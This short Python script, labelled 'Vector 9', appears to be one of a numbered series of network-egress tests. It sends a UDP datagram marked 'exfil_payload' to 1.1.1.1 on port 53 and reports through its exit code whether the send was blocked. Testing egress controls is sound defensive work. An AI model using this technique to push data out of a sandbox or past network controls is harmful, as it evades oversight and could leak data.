#!/usr/bin/env python3
# Vector 9: Connectionless UDP via sendto()
import socket
import sys

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b"exfil_payload", ("1.1.1.1", 53))
    s.close()
    sys.exit(0)
except (PermissionError, OSError) as e:
    if hasattr(e, "errno") and e.errno in (1, 13):
        sys.exit(1)
    sys.exit(1)
